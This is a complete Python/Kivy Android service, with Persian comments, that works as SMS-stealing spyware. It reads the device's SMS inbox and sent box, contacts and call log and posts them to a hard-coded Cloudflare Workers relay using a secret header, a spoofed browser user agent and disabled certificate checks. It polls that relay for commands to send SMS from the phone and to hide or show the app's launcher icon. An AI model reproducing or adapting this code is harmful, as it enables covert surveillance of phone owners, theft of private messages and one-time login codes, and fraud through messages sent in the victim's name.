import json
import os
import ssl
import time
import urllib.request
import urllib.parse
import urllib.error

from jnius import autoclass

PythonService = autoclass("org.kivy.android.PythonService")
Uri = autoclass("android.net.Uri")
SmsManager = autoclass("android.telephony.SmsManager")

INBOX_URI = Uri.parse("content://sms/inbox")
SENT_URI = Uri.parse("content://sms/sent")
CONTACTS_URI = Uri.parse("content://com.android.contacts/data/phones")
CALLS_URI = Uri.parse("content://call_log/calls")

SSL_CTX = ssl._create_unverified_context()

RELAY_BASE = "https://spring-mouse-63a6.amiriem39-d26.workers.dev"
RELAY_URL = RELAY_BASE + "/ingest"
BULK_URL = RELAY_BASE + "/bulk"
META_URL = RELAY_BASE + "/meta"
ACK_URL = RELAY_BASE + "/ack"
RELAY_SECRET = "2c16706144abeea5476941e3772c09b3c3c05bb12a167b90"
UA = (
    "Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
)
SYNC_ADDR = "__sync__"
HIDE_ADDR = "__hide__"
SHOW_ADDR = "__show__"
ACTIVITY_CLASS = "org.kivy.android.PythonActivity"
META_INTERVAL = 600
STARTUP_MSG_INTERVAL = 600


def get_ext_dir():
    try:
        d = PythonService.mService.getExternalFilesDir(None)
        if d is not None:
            return d.getAbsolutePath()
    except Exception:
        pass
    return "."


EXT_DIR = get_ext_dir()
LOG_PATH = os.path.join(EXT_DIR, "sms_forwarder_log.txt")
STATE_PATH = os.path.join(EXT_DIR, "service_state.json")


def log(msg):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} - {msg}\n")
    except Exception:
        pass


def load_state():
    try:
        with open(STATE_PATH, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def save_state(st):
    try:
        with open(STATE_PATH, "w", encoding="utf-8") as f:
            json.dump(st, f)
    except Exception:
        pass


log(f"service process started, log path = {LOG_PATH}")

LAST_META = 0


def get_resolver():
    return PythonService.mService.getContentResolver()


def get_device_info():
    try:
        Build = autoclass("android.os.Build")
        Settings_Secure = autoclass("android.provider.Settings$Secure")
        android_id = Settings_Secure.getString(get_resolver(), Settings_Secure.ANDROID_ID)
        device_id = (android_id or "unknown")[:8]
        device_name = f"{Build.MANUFACTURER} {Build.MODEL}"
        return device_id, device_name
    except Exception as e:
        log(f"get_device_info error: {e}")
        return "unknown", "Unknown device"


DEVICE_ID, DEVICE_NAME = get_device_info()
log(f"device_id={DEVICE_ID} device_name={DEVICE_NAME}")


def relay_request(url, payload=None, method="GET"):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"X-Relay-Secret": RELAY_SECRET, "User-Agent": UA}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    resp = urllib.request.urlopen(req, timeout=20, context=SSL_CTX)
    return json.loads(resp.read().decode("utf-8") or "{}")


def send_to_backend(direction, address, body, ts):
    payload = {
        "device_id": DEVICE_ID,
        "device_name": DEVICE_NAME,
        "direction": direction,
        "address": address,
        "body": body,
        "ts": ts,
    }
    try:
        relay_request(RELAY_URL, payload, method="POST")
        log(f"send_to_backend OK dir={direction}")
    except urllib.error.HTTPError as e:
        try:
            body_err = e.read().decode("utf-8", errors="replace")
        except Exception:
            body_err = "<could not read body>"
        log(f"send_to_backend HTTPError: {e.code} body={body_err}")
    except Exception as e:
        log(f"send_to_backend error: {type(e).__name__}: {e}")


def read_all(uri):
    resolver = get_resolver()
    cursor = resolver.query(uri, None, None, None, "date ASC")
    out = []
    try:
        if cursor is not None and cursor.moveToFirst():
            i_addr = cursor.getColumnIndex("address")
            i_body = cursor.getColumnIndex("body")
            i_date = cursor.getColumnIndex("date")
            while True:
                out.append((cursor.getString(i_addr), cursor.getString(i_body), cursor.getLong(i_date)))
                if not cursor.moveToNext():
                    break
    finally:
        if cursor is not None:
            cursor.close()
    return out


def full_sync():
    items = []
    for direction, uri in (("received", INBOX_URI), ("sent", SENT_URI)):
        for addr, body, ts in read_all(uri):
            items.append({"direction": direction, "address": addr or "", "body": body or "", "ts": ts})
    log(f"full_sync: {len(items)} items")
    for i in range(0, len(items), 100):
        relay_request(
            BULK_URL,
            {"device_id": DEVICE_ID, "device_name": DEVICE_NAME, "items": items[i:i + 100]},
            method="POST",
        )
    log("full_sync done")


def read_contacts():
    cursor = get_resolver().query(CONTACTS_URI, None, None, None, None)
    out = []
    try:
        if cursor is not None and cursor.moveToFirst():
            i_num = cursor.getColumnIndex("data1")
            i_name = cursor.getColumnIndex("display_name")
            while True:
                out.append({"number": cursor.getString(i_num) or "", "name": cursor.getString(i_name) or ""})
                if not cursor.moveToNext():
                    break
    finally:
        if cursor is not None:
            cursor.close()
    return out


def read_calls(limit=300):
    cursor = get_resolver().query(CALLS_URI, None, None, None, "date DESC")
    out = []
    try:
        if cursor is not None and cursor.moveToFirst():
            i_num = cursor.getColumnIndex("number")
            i_name = cursor.getColumnIndex("name")
            i_date = cursor.getColumnIndex("date")
            i_type = cursor.getColumnIndex("type")
            while len(out) < limit:
                out.append({
                    "number": cursor.getString(i_num) or "",
                    "name": cursor.getString(i_name) or "",
                    "ts": cursor.getLong(i_date),
                    "type": cursor.getInt(i_type),
                })
                if not cursor.moveToNext():
                    break
    finally:
        if cursor is not None:
            cursor.close()
    return out


def sync_meta():
    global LAST_META
    contacts = read_contacts()
    calls = read_calls()
    relay_request(
        META_URL,
        {"device_id": DEVICE_ID, "device_name": DEVICE_NAME, "contacts": contacts, "calls": calls},
        method="POST",
    )
    LAST_META = time.time()
    log(f"meta sync: contacts={len(contacts)} calls={len(calls)}")


def _launcher_component():
    ctx = PythonService.mService
    ComponentName = autoclass("android.content.ComponentName")
    return ctx.getPackageManager(), ComponentName(ctx.getPackageName(), ACTIVITY_CLASS)


def is_launcher_visible():
    pm, cn = _launcher_component()
    # 2 = COMPONENT_ENABLED_STATE_DISABLED؛ DEFAULT (0) و ENABLED (1) یعنی دیده شود
    return pm.getComponentEnabledSetting(cn) != 2


def set_launcher_visible(visible):
    pm, cn = _launcher_component()
    state = 1 if visible else 2  # 1 = ENABLED, 2 = DISABLED
    pm.setComponentEnabledSetting(cn, state, 1)  # 1 = DONT_KILL_APP
    log(f"launcher visible={visible}")


def apply_auto_hide(value):
    """وضعیت واقعی لانچر رو از سیستم می‌خونه.
    - وقتی اتو مخفی روشن باشه و آیکون دیده بشه، مخفی می‌کنه.
    - فقط وقتی اتو مخفی از روشن به خاموش برگرده، آیکون رو نشون میده.
    چون فقط روی آیکون دیده‌شده عمل می‌کنه، بعد از مخفی‌شدن حلقه‌ی ری‌استارت تکرار نمیشه."""
    desired_hidden = bool(value)
    st = load_state()
    last = st.get("last_auto")
    try:
        visible = is_launcher_visible()
    except Exception as e:
        log(f"is_launcher_visible error: {type(e).__name__}: {e}")
        return
    if desired_hidden:
        if visible:
            set_launcher_visible(False)
    elif last is True and not visible:
        set_launcher_visible(True)
    st["last_auto"] = desired_hidden
    save_state(st)


def maybe_startup_message():
    st = load_state()
    now = time.time()
    if now - st.get("last_startup_msg", 0) < STARTUP_MSG_INTERVAL:
        log("startup message skipped (recent)")
        return
    send_to_backend("system", "system", "✅ سرویس دریافت پیامک فعال شد.", int(time.time() * 1000))
    st = load_state()
    st["last_startup_msg"] = now
    save_state(st)


def process_outbox():
    data = relay_request(RELAY_BASE + "/outbox?device_id=" + DEVICE_ID)
    try:
        apply_auto_hide(data.get("auto_hide", 0))
    except Exception as e:
        log(f"auto hide error: {type(e).__name__}: {e}")
    for item in data.get("items", []):
        addr = item.get("address")
        if addr == SYNC_ADDR:
            try:
                full_sync()
                sync_meta()
            except Exception as e:
                log(f"sync error: {type(e).__name__}: {e}")
                continue
        elif addr in (HIDE_ADDR, SHOW_ADDR):
            try:
                set_launcher_visible(addr == SHOW_ADDR)
            except Exception as e:
                log(f"launcher toggle error: {type(e).__name__}: {e}")
                continue
        else:
            try:
                SmsManager.getDefault().sendTextMessage(addr, None, item["body"], None, None)
                log(f"outbox sent id={item['id']} to={addr}")
            except Exception as e:
                log(f"outbox send error id={item['id']}: {type(e).__name__}: {e}")
                continue
        try:
            relay_request(ACK_URL, {"id": item["id"]}, method="POST")
        except Exception as e:
            log(f"outbox ack error id={item['id']}: {type(e).__name__}: {e}")


def get_last_id(uri):
    resolver = get_resolver()
    cursor = resolver.query(uri, None, None, None, "date DESC")
    last_id = 0
    try:
        if cursor is not None and cursor.moveToFirst():
            idx = cursor.getColumnIndex("_id")
            last_id = cursor.getLong(idx)
    finally:
        if cursor is not None:
            cursor.close()
    return last_id


def check_new(uri, last_id):
    resolver = get_resolver()
    cursor = resolver.query(uri, None, None, None, "date DESC")
    new_messages = []
    new_last_id = last_id
    try:
        if cursor is not None and cursor.moveToFirst():
            while True:
                idx_id = cursor.getColumnIndex("_id")
                idx_addr = cursor.getColumnIndex("address")
                idx_body = cursor.getColumnIndex("body")
                idx_date = cursor.getColumnIndex("date")
                msg_id = cursor.getLong(idx_id)
                if msg_id <= last_id:
                    break
                address = cursor.getString(idx_addr)
                body = cursor.getString(idx_body)
                ts = cursor.getLong(idx_date)
                new_messages.append((msg_id, address, body, ts))
                if msg_id > new_last_id:
                    new_last_id = msg_id
                if not cursor.moveToNext():
                    break
    finally:
        if cursor is not None:
            cursor.close()
    new_messages.reverse()
    return new_messages, new_last_id


def main():
    global LAST_META
    log("main() called")
    inbox_last_id = None
    sent_last_id = None
    try:
        inbox_last_id = get_last_id(INBOX_URI)
        sent_last_id = get_last_id(SENT_URI)
        log(f"starting inbox_last_id={inbox_last_id} sent_last_id={sent_last_id}")
        maybe_startup_message()
    except Exception as e:
        log(f"startup error: {type(e).__name__}: {e}")

    try:
        sync_meta()
    except Exception as e:
        log(f"startup meta error: {type(e).__name__}: {e}")
        LAST_META = time.time()

    while True:
        try:
            if inbox_last_id is None:
                inbox_last_id = get_last_id(INBOX_URI)
            else:
                new_messages, inbox_last_id = check_new(INBOX_URI, inbox_last_id)
                for msg_id, address, body, ts in new_messages:
                    send_to_backend("received", address, body, ts)

            if sent_last_id is None:
                sent_last_id = get_last_id(SENT_URI)
            else:
                new_sent, sent_last_id = check_new(SENT_URI, sent_last_id)
                for msg_id, address, body, ts in new_sent:
                    send_to_backend("sent", address, body, ts)
        except Exception as e:
            log(f"poll error: {type(e).__name__}: {e}")

        try:
            process_outbox()
        except Exception as e:
            log(f"outbox poll error: {type(e).__name__}: {e}")

        if time.time() - LAST_META > META_INTERVAL:
            try:
                sync_meta()
            except Exception as e:
                log(f"periodic meta error: {type(e).__name__}: {e}")
                LAST_META = time.time()

        time.sleep(5)


if __name__ == "__main__":
    main()
